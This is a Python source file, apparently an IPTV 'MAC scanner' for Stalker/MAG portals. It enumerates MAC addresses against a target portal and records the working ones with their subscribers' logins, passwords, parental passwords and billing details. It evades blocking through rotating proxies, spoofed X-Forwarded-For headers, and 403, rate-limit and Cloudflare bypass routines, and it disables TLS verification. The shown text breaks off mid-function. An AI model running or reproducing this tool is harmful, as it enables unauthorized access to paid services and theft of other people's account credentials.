# -*- coding: utf-8 -*-
CN='; stb_lang=en; timezone=Europe%2FParis; adid=2aedad3689e60c66185a2c7febb1f918'
CM='stalker_portal/server/load.php - httpS'
CL='portal.php - httpS'
CK='portal.php - Real Blue'
CJ='stalker_portal/server/load.php - «▣»'
CI='stalker_portal/server/load.php - old'
CH='🏴\u200d☠️'
CG='Unlimited'
CF='unavailable'
CE='available'
CD='expired'
CC='locked'
CB='unlocked'
CA='Unlimit'
C9='expire'
C8='\x1b[1;33m'
C7='TLS13-CHACHA20-POLY1305-SHA256:TLS13-AES-128-GCM-SHA256:TLS13-AES-256-GCM-SHA384:ECDHE:!COMPLEMENTOFDEFAULT'
C6='Lavf/57.83.100'
C5='Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/533.3 (KHTML, like Gecko) MAG200 stbapp ver: 4 rev: 2721 Mobile Safari/533.3'
C4='Client-IP'
C3='country'
C2='Attesa'
C1='Fallito'
C0='Nessuno'
B_='Nessuna protezione'
Bz='stalker_portal'
By='\x1b[1;36m╰────────────────────────────────────────────────────╯\x1b[0m'
Bx='Wɪɴᴅᴏᴡs'
Bw='Windows'
Bv='cloudscraper'
Bu='colorama'
Bt='requests'
Bs=ValueError
Br=ImportError
BZ='𝙑𝙋𝙉「 𝙇𝙊𝘾𝙆𝙀𝘿 」🔒 🔴'
BY='null'
BX='ⓃⓄ ⒾⓂⒶⒼⒺ 📛'
BW='unicode-escape'
BV='%d-%m-%Y %H:%M:%S'
BU='/stalker_portal'
BT='\x1b[0m'
BS='proxy/http_proxies.txt'
BR='https://'
BQ='TLS13-CHACHA20-POLY1305-SHA256:TLS13-AES-128-GCM-SHA256:TLS13-AES-256-GCM-SHA384:ECDHE:!COMP'
BP='Aɴᴅʀᴏɪᴅ'
BO='/sdcard/'
BN='emoji-country-flag'
BM='install'
BL='pip'
BK=round
BJ=FileNotFoundError
B5='; stb_lang=en; timezone=Europe%2FParis;'
B4='Not Checked'
B3='Error'
B2='c/portal.php'
B1='/sdcard/sounds'
B0='Hits'
A_=quit
Ai='gabri'
Ah='X-Forwarded-For'
Ag='portal.php'
Af='Proxy'
Ae='combo'
Ad=range
AV='Model: MAG254; Link: Ethernet'
AU='Keep-Alive'
AT='gzip, deflate'
AS='mac='
AR='application/json,application/javascript,text/javascript,text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8'
AQ='X-User-Agent'
AP='Cookie'
AO='Referer'
AN='\n'
AB='Connection'
AA='Accept'
A9='Accept-Encoding'
A8='User-Agent'
A7='\\/'
A2=isinstance
y='https'
x=open
s=','
r='2'
q=len
i='clear'
h='cls'
f='nt'
d='utf-8'
a='N/A'
g='http'
c='http://'
b=None
H=':'
Z='1'
G=input
X='/c/'
W=True
V='stalker_portal/server/load.php'
U=int
Q='://'
P='"'
N=Exception
K=False
I='/'
C=str
B=print
A=''
import sys as e,os as F,platform as Aj,subprocess as Ak,importlib.util,shutil,random as Y,time as O,datetime as B6,json,re,threading as B7,urllib.request,socket,hashlib as t,marshal,base64,codecs,pathlib
def CO(package):
	A=package;B(f"[1;33m[Install] Module '{A}' not found. Installing...[0m")
	try:Ak.check_call([e.executable,'-m',BL,BM,A]);B(f"[1;32m[Install] Module '{A}' installed successfully.[0m")
	except Ak.CalledProcessError as C:B(f"[1;31m[Error] Failed to install '{A}'. Please install it manually: pip install {A}[0m");B(f"Error details: {C}")
	except BJ:B(f"[1;31m[Error] 'pip' command not found. Ensure Python and pip are correctly installed and in your PATH.[0m")
CP={Bt:Bt,Bu:Bu,Bv:Bv,'flag':BN,'socks':'PySocks'}
B('\x1b[1;34m[Check] Verifying required modules...\x1b[0m')
for(Ba,CQ)in CP.items():
	CR=importlib.util.find_spec(Ba)
	if CR is b:CO(CQ)
	else:B(f"[1;32m[Check] Module '{Ba}' found.[0m")
B('\x1b[1;34m[Check] Module verification complete.\x1b[0m\n')
import shutil
z=Aj.system()
if z==Bw:M='./';z=Bx
else:M=BO;z=BP
B('\x1b[1;32m[Check] Script execution started.\x1b[0m')
if not F.path.exists(M+B0):F.makedirs(M+B0)
if not F.path.exists(M+Ae):F.makedirs(M+Ae)
if not F.path.exists(M+Af):F.makedirs(M+Af)
if z==BP and not F.path.exists(B1):F.makedirs(B1)
B8=F.path.join(M,Ae)
if not F.path.exists(B8):
	try:F.makedirs(B8);B(f"[1;32m[Directory] Created 'combo' directory at {B8}[0m")
	except N as A3:B(f"[1;31m[Error] Failed to create 'combo' directory: {A3}[0m")
def CS():
	G=M+Af;C=F.path.join(G,'http_proxies.txt');H='https://api.proxyscrape.com/v2/?request=getproxies&protocol=http&timeout=10000&country=all&ssl=all&anonymity=all';B(f"[1;34m[Proxy Download] Attempting to download HTTP proxies to {C}...[0m")
	try:
		import requests as E;D=E.get(H,timeout=15);D.raise_for_status()
		if D.text.strip():
			with x(C,'w')as I:I.write(D.text)
			B(f"[1;32m[Proxy Download] Successfully downloaded and saved proxies.[0m")
		else:B(f"[1;33m[Proxy Download] Warning: Downloaded proxy list is empty.[0m")
	except E.exceptions.RequestException as A:B(f"[1;31m[Proxy Download] Error downloading proxies: {A}[0m");B(f"[1;33m[Proxy Download] Please ensure you have an internet connection or manually place proxies in {C}.[0m")
	except IOError as A:B(f"[1;31m[Proxy Download] Error writing proxy file: {A}[0m")
	except N as A:B(f"[1;31m[Proxy Download] An unexpected error occurred: {A}[0m")
CS()
try:import requests as L,random as Y;from colorama import Fore;import cloudscraper
except:
	F.system('pip install requests');F.system('pip install urllib3');F.system('pip install colorama');F.system('pip install time')
	try:import cloudscraper
	except Br:
		B('\x1b[1;33m[Install] cloudscraper not found. Installing...\x1b[0m');F.system('pip install cloudscraper')
		try:import cloudscraper;B('\x1b[1;32m[Install] cloudscraper installed successfully.\x1b[0m')
		except Br:B('\x1b[1;31m[Error] Failed to install cloudscraper. Please install it manually: pip install cloudscraper\x1b[0m');e.exit(1)
import requests as L,random as Y,urllib3 as AC,sys as e,time as O
from colorama import Fore
from urllib3.exceptions import InsecureRequestWarning as A0
import socket
AC.disable_warnings(A0)
AC.util.ssl_.DEFAULT_CIPHERS=BQ
J=g
CT='\x1b[1;36m\n\x1b[0m\x1b[1;32m╔════════════════════════════════════════════════════════════╗\n\x1b[1;36m║\x1b[1;37m ╾╌╼✬💯 \x1b[1;35mᴍᴀᴄ ꜱᴄᴀɴɴᴇʀ ʙʏ ɢᴀʙʀɪ\x1b[1;37m 🏆✬╾╌╼                   \x1b[1;36m\n\x1b[1;36m║\x1b[1;37m IP BYPASS : \x1b[1;32mACTIVE ●💯\x1b[1;37m                                \x1b[1;36m\n\x1b[1;36m║\x1b[1;37m ✪ \x1b[1;33mᴘʏ ᴄᴏɴғɪɴɢ ʙʏ ɢᴀʙʀɪ\x1b[1;37m ✪                              \x1b[1;36m\n\x1b[1;32m╚════════════════════════════════════════════════════════════╝\x1b[0m\n╭───────────────────────────────🔹 \x1b[1;36mImportant Notice\x1b[0m 🔹───────────────────────────────╮\n│ \x1b[1;33m🌐 Unable to start the scan. Please ensure the following:\x1b[0m\n│   1️⃣ \x1b[1;34mUse a reliable VPN to avoid IP blocks.\x1b[0m\n│   2️⃣ \x1b[1;34mCheck your proxy settings if enabled.\x1b[0m\n│   3️⃣ \x1b[1;34mVerify your combo file for valid MAC addresses.\x1b[0m\n│   4️⃣ \x1b[1;34mEnsure your internet connection is stable.\x1b[0m\n│ \x1b[1;33m🔄 Restart the scan after addressing the above issues.\x1b[0m\n╰────────────────────────────────────────────────────────────────────────────╯         \n'
F.system(h if F.name==f else i)
B(CT)
try:CU,CV=shutil.get_terminal_size(fallback=(80,24));B(f"[1;36m╭───────────────🔹 [1;37mScreen Info[1;36m 🔹───────────────╮[0m");B(f"[1;36m│[0m 💻 [1;33mDetected Terminal Size:[0m [1;37m{CU}x{CV}[0m");B(f"[1;36m╰────────────────────────────────────────────────────╯[0m\n")
except N as A3:B(f"[1;33m[Warning] Could not detect terminal size: {A3}[0m\n")
AW=G('\x1b[0;94mChoose a nickname for the scan\nNickname: \x1b[0m')
if AW==A:AW='ᴍᴀᴄ ꜱᴄᴀɴɴᴇʀ ʙʏ ɢᴀʙʀɪ'
R=G('Url&Port:\x1b[0m ')
if c in R:R=R.split(Q)[1];R=R.split(I)[0]
R=R.replace(X,A)
R=R.replace('/c',A)
R=R.replace(I,A)
E=R
CW=J+Q+R
u=E
if not u.startswith((c,BR)):u=J+Q+u
B('\n\x1b[1;36m╭───────────────🔹 Controlli Iniziali Portale 🔹───────────────╮\x1b[0m')
try:
	B('\x1b[1;36m│\x1b[0m 🔍 \x1b[1;33mEsecuzione controllo di accessibilità del portale...\x1b[0m')
	def Bb(url):
		A=url
		try:
			C=L.get(A,timeout=5,verify=K)
			if C.status_code==200:B(f"Portal {A} is accessible.")
			else:B(f"Portal {A} returned status code: {C.status_code}")
		except N as D:B(f"Error accessing portal {A}: {D}")
	Bb(u);O.sleep(2)
except N as A3:B(f"[1;31m[Error] Errore durante il controllo di accessibilità: {A3}[0m")
def CX(portal_url,portal_type):B('\x1b[1;36m╭───────────────🔹 Portal Type Check 🔹───────────────╮\x1b[0m');B(f"[1;36m│[0m 🌐 [1;33mPortal URL:[0m [1;34m{portal_url}[0m");B(f"[1;36m│[0m 🔍 [1;33mDetected Portal Type:[0m [1;32m{portal_type}[0m");B(By)
try:
	B('\x1b[1;36m│\x1b[0m 🔍 \x1b[1;33mVerifica tipologia portale in corso...\x1b[0m')
	if Bz in u:Al='Stalker';D=V
	elif B2 in u:Al='c/portal';D=B2
	else:Al='Standard';D=Ag
	CX(u,Al);B(f"[1;36m│[0m ℹ️ [1;34mEndpoint impostato: {D}[0m");O.sleep(2)
except N as A3:B(f"[1;31m[Error] Errore durante il controllo della tipologia del portale: {A3}[0m")
B('\x1b[1;36m│\x1b[0m 🛡️ \x1b[1;33mEsecuzione controllo protezioni del portale...\x1b[0m')
def AX():return f"{Y.randint(1,255)}.{Y.randint(0,255)}.{Y.randint(0,255)}.{Y.randint(1,255)}"
def CY(url,headers=b):
	A=headers
	try:
		E=M+BS
		try:
			with x(E,'r')as F:D=[A.strip()for A in F if A.strip()]
			if D:
				C=Y.choice(D);G={g:f"http://{C}",y:f"http://{C}"};B(f"[1;34m[Proxy] Tentativo con proxy: {C}[0m")
				if A is b:A={}
				A[Ah]=AX();H=L.get(url,headers=A,proxies=G,timeout=10,verify=K);return H
			else:B(f"[1;33m[Proxy] Nessun proxy disponibile, usando richiesta diretta[0m")
		except N as I:B(f"[1;31m[Proxy Error] {I}[0m")
		if A is b:A={}
		if Ah not in A:A[Ah]=AX()
		return L.get(url,headers=A,timeout=10,verify=K)
	except N as J:B(f"[1;31m[Error] Request error: {J}[0m");return
def CZ(portal_url,portal_type,protection,proxy_status):A=f"""
╭─────────────────────🔹 [1;36mPortal Details[0m 🔹─────────────────────╮
│ [1;33m🌐 Portal URL:[0m [1;34m{portal_url}[0m
│ [1;33m⚙️ Portal Type:[0m [1;32m{portal_type}[0m
│ [1;33m🛡️ Detected Protection:[0m [1;35m{protection}[0m
│ [1;33m🌍 Proxy Status:[0m [1;36m{proxy_status}[0m
╰──────────────────────────────────────────────────────────────╯
""";B(A);O.sleep(2)
def Ca(url):
	C=url;global v,l;B(f"[1;34m[Check] Verificando protezioni per {C}[0m")
	try:
		E=L.get(C,timeout=5,verify=K);A=E.status_code
		if A==200:v=B_;l=C0;B(f"[1;32m[Protection] Nessuna protezione rilevata.[0m");return W
		elif A==403:
			v='Forbidden (403)';B(f"[1;33m[Protection] Rilevata protezione 403 (Accesso negato). Tentativo di bypass...[0m");D=CY(C)
			if D and D.status_code==200:l=f"HTTP Proxy ({D.request.proxies.get(g,a)})";B(f"[1;32m[Protection] Bypass 403 riuscito con proxy.[0m");return W
			else:l=C1;B(f"[1;31m[Protection] Bypass 403 fallito. La scansione principale procederà comunque.[0m");return W
		elif A==429:v='Rate Limiting (429)';B(f"[1;33m[Protection] Rilevato rate limiting (429). Attesa...[0m");O.sleep(3);l=C2;return W
		else:v=f"Altro ({A})";l=a;B(f"[1;33m[Protection] Tipo di protezione sconosciuto: {A}.[0m");return K
	except N as F:v=B3;l=B3;B(f"[1;31m[Error] Errore durante il controllo protezioni: {F}[0m");return K
Ca(u)
CZ(u,Al,v,l)
def Cb(hostname):
	C=hostname;H=a;J=a;M=a;F=a;E=a;B('\x1b[1;36m╭───────────────🔹 Server Information 🔹───────────────╮\x1b[0m');B('\x1b[1;36m│\x1b[0m 🔍 \x1b[1;33mFetching server details...\x1b[0m')
	try:
		from urllib.parse import urlsplit as P
		if not C.startswith((c,BR)):D=P(f"//{C}").hostname
		else:D=P(C).hostname
		if not D:D=C.split(I)[0]
		H=socket.gethostbyname(D);B(f"[1;36m│[0m 💻 [1;33mServer IP:[0m [1;34m{H}[0m")
		try:
			R=f"http://ip-api.com/json/{D}";Q=L.get(R,timeout=5,verify=K);Q.raise_for_status();A=Q.json()
			if A.get('status')=='success':
				J=A.get(C3,a);M=A.get('city',a);F=A.get('isp',a);E=A.get('org',a);B(f"[1;36m│[0m 🌍 [1;33mLocation:[0m [1;37m{M}, {J}[0m");B(f"[1;36m│[0m 🏢 [1;33mProvider (ISP):[0m [1;35m{F}[0m")
				if E and E!=F:B(f"[1;36m│[0m 🏢 [1;33mOrganization:[0m [1;35m{E}[0m")
			else:B(f"[1;36m│[0m ⚠️ [1;31mGeolocation API Error:[0m {A.get('message','Unknown error')}")
		except L.exceptions.RequestException as G:B(f"[1;36m│[0m ⚠️ [1;31mGeolocation Request Failed:[0m {G}")
		except json.JSONDecodeError:B(f"[1;36m│[0m ⚠️ [1;31mFailed to parse geolocation response.[0m")
	except socket.gaierror:B(f"[1;36m│[0m ⚠️ [1;31mCould not resolve hostname:[0m {C}")
	except N as G:B(f"[1;36m│[0m ⚠️ [1;31mAn error occurred:[0m {G}")
	B(By);O.sleep(2)
Cb(E)
G('\n\x1b[1;33mPremi Invio per avviare la scansione...\x1b[0m')
import requests as L,random as Y
def D2(url,headers=b,proxies=b,timeout=5):
	for C in Ad(3):
		try:D=L.get(url,headers=headers,proxies=proxies,timeout=timeout,verify=K);return D
		except(L.ConnectionError,L.Timeout)as A:B(f"[1;33m[Retry] Tentativo {C+1}/3 fallito: {A}[0m");O.sleep(1)
		except N as A:B(f"[1;31m[Error] Errore imprevisto: {A}[0m");break
def D3(file_path):
	A=[]
	try:
		with x(file_path,'r')as C:A=[A.strip()for A in C if A.strip()]
	except BJ:B('\x1b[1;31m[Error] Proxy file not found.\x1b[0m')
	return A
def D4(url,proxies):
	E=proxies
	if not E:B('\x1b[1;33m[Proxy] No proxies available. Using random IP.\x1b[0m');A=AX();F={Ah:A,C4:A};C=L.get(url,headers=F,timeout=10,verify=K);B(f"[1;34m[Random IP] Used IP: {A}[0m")
	else:
		D=Y.choice(E);G={g:f"http://{D}",y:f"http://{D}"}
		try:C=L.get(url,proxies=G,timeout=10,verify=K);B(f"[1;34m[Proxy] Used Proxy: {D}[0m")
		except N as H:B(f"[1;31m[Proxy Error] {H}[0m");C=b
	return C
v=B4
l=B4
AD=[]
A4=0
AE=0
AF=0
Cc=[C5,'Mozilla/5.0 (QtEmbedded; U; Linux; C) AppleWebKit/533.3 (KHTML, like Gecko) MAG250 stbapp ver: 2 rev: 250 Safari/533.3','Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36','Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:89.0) Gecko/20100101 Firefox/89.0','Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.1.1 Safari/605.1.15','STB_CLIENT/0.1 (Vendor/Model)',C6,'Dalvik/2.1.0 (Linux; U; Android 7.1.2; MAG425A Build/N2G47H)','VLC/3.0.11 LibVLC/3.0.11','Kodi/18.9 (Linux; Android 9; Build/PI)']
def D5(url):
	B('\x1b[1;33m[Bypass] Attempting to bypass IP Block...\x1b[0m')
	try:
		C=p();A=L.get(url,proxies=C,timeout=10,verify=K)
		if A.status_code==200:B('\x1b[1;32m[Bypass] IP Block bypass successful.\x1b[0m');return A
		else:B('\x1b[1;31m[Bypass] IP Block bypass failed.\x1b[0m')
	except N as D:B(f"[1;31m[Bypass] Error during IP Block bypass: {D}[0m")
def Bb(url):
	try:A=L.get(url,timeout=5,verify=K);return A.status_code,A
	except N as C:B(f"[1;31m[Error] Connection error: {C}[0m");return b,b
def Cd(url,headers,proxies):
	B('\x1b[1;33m[Bypass] Cloudflare protection detected. Attempting bypass with proxy...\x1b[0m');G=cloudscraper.create_scraper();D=M+BS;A=[]
	try:
		with x(D,'r')as H:A=[A.strip()for A in H if A.strip()]
		if not A:B(f"[1;33m[Proxy] No proxies found in {D}. Cannot attempt Cloudflare bypass with proxy.[0m");return
	except BJ:B(f"[1;31m[Error] Proxy file not found: {D}. Cannot attempt Cloudflare bypass with proxy.[0m");return
	except N as E:B(f"[1;31m[Error] Failed to load proxies: {E}[0m");return
	if A:
		C=Y.choice(A);I={g:f"http://{C}",y:f"http://{C}"};B(f"[1;34m[Proxy] Attempting Cloudflare bypass with proxy: {C}[0m")
		try:
			F=G.get(url,headers=headers,proxies=I,timeout=15,verify=K)
			if F.status_code==200:B('\x1b[1;32m[Bypass] Successfully bypassed Cloudflare protection with proxy.\x1b[0m');return F
			else:B(f"[1;31m[Bypass] Failed to bypass Cloudflare with proxy. Status code: {F.status_code}[0m");return
		except N as E:B(f"[1;31m[Bypass Error] Error during Cloudflare bypass with proxy {C}: {E}[0m");return
import logging
from requests.packages.urllib3.exceptions import InsecureRequestWarning as A0
L.packages.urllib3.util.ssl_.DEFAULT_CIPHERS='TLS_AES_128_GCM_SHA256:TLS_CHACHA20_POLY1305_SHA256:TLS_AES_256_GCM_SHA384:TLS_ECDHE_ECDSA_WITH_AES_128_GCM_SHA256:TLS_ECDHE_RSA_WITH_AES_128_GCM_SHA256:TLS_ECDHE_ECDSA_WITH_CHACHA20_POLY1305_SHA256:TLS_ECDHE_RSA_WITH_CHACHA20_POLY1305_SHA256:TLS_ECDHE_ECDSA_WITH_AES_256_GCM_SHA384:TLS_ECDHE_RSA_WITH_AES_256_GCM_SHA384:TLS_ECDHE_ECDSA_WITH_AES_256_CBC_SHA:TLS_ECDHE_ECDSA_WITH_AES_128_CBC_SHA:TLS_ECDHE_RSA_WITH_AES_128_CBC_SHA:TLS_ECDHE_RSA_WITH_AES_256_CBC_SHA:TLS_RSA+AESGCM:RSA+AES:RSA+HIGH:!aNULL:!eNULL:!MD5:!3DES'
L.packages.urllib3.disable_warnings(A0)
logging.captureWarnings(W)
import unicodedata
from urllib.parse import urlsplit
L.packages.urllib3.util.ssl_.DEFAULT_CIPHERS=C7
F.system(h if F.name==f else i)
from colorama import Fore,Back,Style
try:import flag
except:Ak.check_call([e.executable,'-m',BL,BM,BN]);import flag
try:import androidhelper as Ce;Cf=Ce.Android()
except:pass
z=Aj.system()
if z==Bw:M='./';z=Bx
else:M=BO;z=BP
D6=Aj.machine()
D7=Aj.python_implementation()
if not F.path.exists(M+B0):F.makedirs(M+B0)
if not F.path.exists(M+Ae):F.makedirs(M+Ae)
if not F.path.exists(M+Af):F.makedirs(M+Af)
if not F.path.exists(B1):F.makedirs(B1)
import logging
from requests.packages.urllib3.exceptions import InsecureRequestWarning as A0
logging.captureWarnings(W)
from urllib.parse import urlsplit
L.packages.urllib3.util.ssl_.DEFAULT_CIPHERS=C7
D8=C8
D9='  \x1b[1m\x1b[7;49;94m'
DA='\x1b[1;30m'
DB=BT
DC='\x1b[1;31m'
DD='\x1b[0;35m'
import time as O,socket,requests as L,urllib3 as AC
from urllib3.exceptions import InsecureRequestWarning as A0
AC.disable_warnings(A0)
AC.util.ssl_.DEFAULT_CIPHERS=BQ
AG=L.session()
DE=C5
try:import flag
except:Ak.check_call([e.executable,'-m',BL,BM,BN]);import flag
def Cg(z):
	for A in z+AN:e.stdout.write(A);e.stdout.flush();O.sleep(.01)
Cg('\n\n \x1b[1;37;44m✬💯 ᴍᴀᴄ ꜱᴄᴀɴɴᴇʀ ʙʏ ɢᴀʙʀɪ 🏆✬   \x1b[0m')
Am=0
DF=0
AH=0
An=0
Ao=0
Ap=0
Aq=0
AY=0
j=A
Bc=0
AI=0
AJ=0
B9=0
Bd=O.time()
def Ch():
	N='░';M='█';L='Unknown';F=A
	for(V,G)in enumerate(AD[-3:]):
		if G:H=G.get(C9,L);O=G.get('mac',L);P='🟢 Unlimited'if CA in C(H)else'🟡 Expiring'if H!=L else'🔴 Expired';F+=f"├ {P}: [1;36m{O}[0m - [1;33m{H}[0m\n"
	if not F:F='├ No hits found yet\n'
	E=A4+AE+AF;D=20
	if E>0:I=U(A4/E*D);J=U(AE/E*D);K=U(AF/E*D)
	else:I=J=K=0
	Q=M*I+N*(D-I);R=M*J+N*(D-J);S=M*K+N*(D-K);T=f"""
╭───────────────🔹 [1;36mHit Analytics[0m 🔹───────────────╮
├ 📊 [1;33mTotal Hits: [1;36m{E}[0m
├─────────────────────────────────────────────────┤
├ 🔴 [1;31mExpired:[0m   {A4}   [0;31m{Q}[0m
├ 🟡 [1;33mExpiring:[0m  {AF}   [0;33m{S}[0m
├ 🟢 [1;32mUnlimited:[0m {AE}   [0;32m{R}[0m
╰─────────────────────────────────────────────────╯

╭───────────────🔹 [1;36mRecent Hits[0m 🔹───────────────╮
{F}╰─────────────────────────────────────────────────╯
""";B(T)
def Ci(mac,panel,uzmanm,bot,cpm,oran,status_code,protection_type,proxy_used,random_ip,bypass_status,mac_stats,m3u_stats,current_user_agent):
	E=current_user_agent;D=m3u_stats;C=mac_stats;F='🔴'
	if protection_type not in[B_,B4,B3]:F='🟢'
	G='🔴'
	if proxy_used not in[C0,B4,C1,B3,a,C2]:G='🟢'
	H=f"""
╭───────────────🔹 [1;36mScan Info[0m 🔹───────────────╮
│ [1;33m🔑 MAC Address:[0m [1;34m{mac}[0m
│ [1;33m🌐 Portal:[0m [1;34m{panel}[0m
│ [1;33m🛠️ Portal Type:[0m [1;32m{uzmanm}[0m
│ [1;33m📅 Scan Date:[0m [1;37m{O.strftime("%d-%m-%Y")}[0m
│ [1;33m🤖 Bots:[0m [1;36m{bot}[0m
│ [1;33m⚡ CPM:[0m [1;36m{cpm}[0m
│ [1;33m📊 Progress:[0m [1;34m{oran}%[0m
│ [1;33m📡 Status Code:[0m {j}{status_code}[0m
│ [1;33m🛡️ Protection:[0m [1;35m{F}[0m
│ [1;33m🌍 Proxy Used:[0m [1;36m{G}[0m
│ [1;33m📌 Random IP:[0m [1;34m{random_ip}[0m
│ [1;33m🔄 Bypass Status:[0m [1;32m{bypass_status}[0m
│ [1;33m👤 User Agent:[0m [1;37m{E[:60]}{"..."if q(E)>60 else A}[0m
├─────────────────────────────────────────────────┤
│ [1;33m📈 MAC Statistics:[0m
│   🟢 [1;32mUnlocked:[0m {C[CB]}
│   🔒 [1;31mLocked:[0m {C[CC]}
│   ⏳ [1;33mExpired:[0m {C[CD]}
│ [1;33m🎥 M3U Statistics:[0m
│   🟢 [1;32mAvailable:[0m {D[CE]}
│   🔴 [1;31mUnavailable:[0m {D[CF]}
╰─────────────────────────────────────────────────╯
""";B('\x1b[H\x1b[J',end=A);B(H,end=A,flush=W)
def Be(mac,bot,total,hitc,status_code,oran,current_user_agent):
	F=total;A=status_code;global Am,AH,An,Ao,Ap,Aq,AY,Ar,DG,j,AY,v,l;global Bc,AI,AJ,B9,Bd;global AD,A4,AE,AF;B=O.time()-Bd
	if B>0:Am=BK(F/B*60)
	else:Am=0
	Bc=U(w)if A2(w,U)or C(w).isdigit()else 0;AI=B7.active_count()-1
	if AI<0:AI=0
	if B>0 and AI>0:B9=BK(F/(B*AI),2)
	else:B9=0
	G=AX();H='🟢 Success'if A==200 else'🔴 Failed';I={CB:Ap,CC:Aq,CD:AY};J={CE:An,CF:Ao};Ci(mac,E,D,bot,Am,oran,A,v,l,G,H,I,J,current_user_agent)
	if A==200:j='\x1b[1m\x1b[32m✔️ Available: '
	elif A==403:j='\x1b[1m\x1b[1;31m⛔ Forbidden: '
	elif A==404:j='\x1b[1m\x1b[1;31m❌ Not Found: '
	elif A==429:j='\x1b[1m\x1b[1m\x1b[93m⚠️ Too Many Requests: '
	elif A==500:j='\x1b[1m\x1b[1m\x1b[93m💥 Server Error: '
	elif A==503:j='\x1b[1m\x1b[1m\x1b[93m🚫 Unavailable: '
	elif A==512:j='\x1b[1m\x1b[1m\x1b[93m❗ Error: '
	elif A==520:j='\x1b[1m\x1b[35m❓ Unknown Error: '
	Ch()
AZ=0
A5=0
AH='\x1b[1;32m'
Ar=BT
DH=A
BA=W
def Cj(bib,vr):B=bib;A=['[✮]','[✮✮]','[✮✮✮]','[✮✮✮✮]','[✮✮✮✮✮]','[✮✮✮✮✮✮]','[✮✮✮✮✮✮✮]','[✮✮✮✮✮✮✮✮]','[✮✮✮✮✮✮✮✮✮]','[✮✮✮✮✮✮✮✮✮✮]','[✮✮✮✮✮✮✮✮✮✮✮]','[✮✮✮✮✮✮✮✮✮✮✮✮]','[✮✮✮✮✮✮✮✮✮✮✮✮✮]','[✮✮✮✮✮✮✮✮✮✮✮✮✮✮]','[✮✮✮✮✮✮✮✮✮✮✮✮✮✮✮]'];O.sleep(.2);e.stdout.write('\r'+A[B%q(A)]+'CheckProxy ');e.stdout.flush()
m=r
AK=Ai
def Ck(mac,trh,real,m3ulink,m3uhost,m3uimage,durum,vpn,livelist,vodlist,serieslist,playerapi,fname,tariff_plan,ls,login,password,tariff_plan_id,bill,expire_billing_date,max_online,parent_password,stb_type,comment,country,settings_password,country_name,scountry,kanalsayisi,filmsayisi,dizisayisi):
	L=kanalsayisi;J=mac;I=trh;F=expire_billing_date;global AH,BB,AW,BA;H=K
	try:
		if F:
			if A2(F,(U,float)):H=float(F)<O.time()
			elif A2(F,C):
				if CA not in F:
					try:R=Bq(F);H=R<=0
					except:H='(-'in F
		if not H and A2(I,C)and I.strip():H='(-'in I
	except N as S:B(f"[1;33m[Warning] Error checking expiration: {S}[0m")
	if H and BA:B(f"[1;33m[Filtered] Expired hit skipped: {J}[0m");return
	M=E;P=real
	if Ai==Ai:
		Q=A
		if D==V:M=C(E)+BU;P=real.replace(X,'/stalker_portal/c/');Q=f"""
╭───────────────🔹 Billing Info 🔹───────────────╮
├ 📅 Billing Date: {bill}
├ ⏳ Expire Date: {F}
├ 👤 Login: {login}
├ 🔑 Password: {password}
├ 📝 Full Name: {fname}
├ 🔒 XXX Password: {parent_password}
├ 🔢 Tariff ID: {tariff_plan_id}
├ 💼 Tariff Plan: {tariff_plan}
├ 🔗 Max Online: {max_online}
├ 📺 STB Type: {stb_type}
├ 🌍 Country: {country}
├ 🔑 Settings Password: {settings_password}
╰ 🗒️ Comment: {comment}
"""
		T=Cm(J);G=f"""
╭───────────────🔹 💯 {AW} 🔹───────────────╮
├  ╾╌╼✬💯 ᴍᴀᴄ ꜱᴄᴀɴɴᴇʀ ʙʏ ɢᴀʙʀɪ 🏆✬╾╌╼                  
├  IP BYPASS : ACTIVE ●💯                                
├  ✪ ᴘʏ ᴄᴏɴғɪɴɢ ʙʏ ɢᴀʙʀɪ ✪   
├ 📅 Scan Date: {O.strftime(BV)}
├ 👤 Hits by: {AW}
├ 🌐 Real URL: {P}
├ 🛠️ Portal Type: {D}
├ 🔗 Portal URL: http://{M}/c/
├ 🖥️ MAC: {J}
├ ⏳ Expiration: {I}
├ ✅ MAC Status: {durum}
├ 🎥 M3U Status: {m3uimage}
├ 🔒 VPN: {vpn}
├ 🌍 Region: {country_name} {Cl(scountry)}
╰ 🔹 Player API: {playerapi}
""";G+=T
		if q(L)>1:G+=f"""
╭───────────────🔹 Content Info 🔹───────────────╮
├ 📺 Channels: {L}
├ 🎬 Films: {filmsayisi}
├ 📚 Series: {dizisayisi}
╰───────────────────────────────────────────────╯
"""
		if m==Z or m==r:G+=f"\n╭───────────────🔹 Channels 🔹───────────────╮\n{livelist}\n╰────────────────────────────────────────────╯\n"
		if m==r:G+=f"""
╭───────────────🔹 Films 🔹───────────────╮
{vodlist}
╰─────────────────────────────────────────╯

╭───────────────🔹 Series 🔹───────────────╮
{serieslist}
╰─────────────────────────────────────────╯
"""
		G+=Q;Cw(G);BB+=1;B(G)
		if BB>=A5:AH=C8
def Cl(scountry):
	B=A;E=A;C=A
	try:D=scountry;B=flag.flag(D);C=B
	except:pass
	return C
def Cm(mac):A=mac;A=A.upper();D=t.md5(A.encode(d)).hexdigest();C=D.upper();B=C[:13];E=t.sha256(A.encode(d)).hexdigest();F=E.upper();G=t.sha256(B.encode(d)).hexdigest();H=G.upper();I=B+'+'+A;J=t.sha256(I.encode(d)).hexdigest();K=J.upper();L=f"""
╭───────────────🔹 Serial Info 🔹───────────────╮
├ 🔑 Serial: {C}
├ ✂️ Serial Cut: {B}
├ 📱 Device ID 1: {F}
├ 📱 Device ID 2: {K}
╰ 🖋️ Signature: {H}
""";return L
def list(listlink,macs,token,livel,user_agent):
	G='title":"';B=A;D=A;E=0
	while W:
		try:H=AG.get(listlink,headers=o(macs,token,user_agent),timeout=15,verify=K);D=C(H.text);break
		except:
			E=E+1;O.sleep(1)
			if E==12:break
	if D.count(G)>1:
		for J in D.split(G):
			try:F=A;F=C(J.split(P)[0].encode(d).decode(BW)).replace(A7,I)
			except:pass
			B=B+F+livel;B=B.replace('{',A)
	list=B;return list
def Bf(cid,user,pas,plink):
	A=BX
	try:
		B=J+Q+plink+'/live/'+C(user)+I+C(pas)+I+C(cid)+'.ts';D=AG.get(B,headers=Bh(),timeout=(2,5),allow_redirects=K,stream=W)
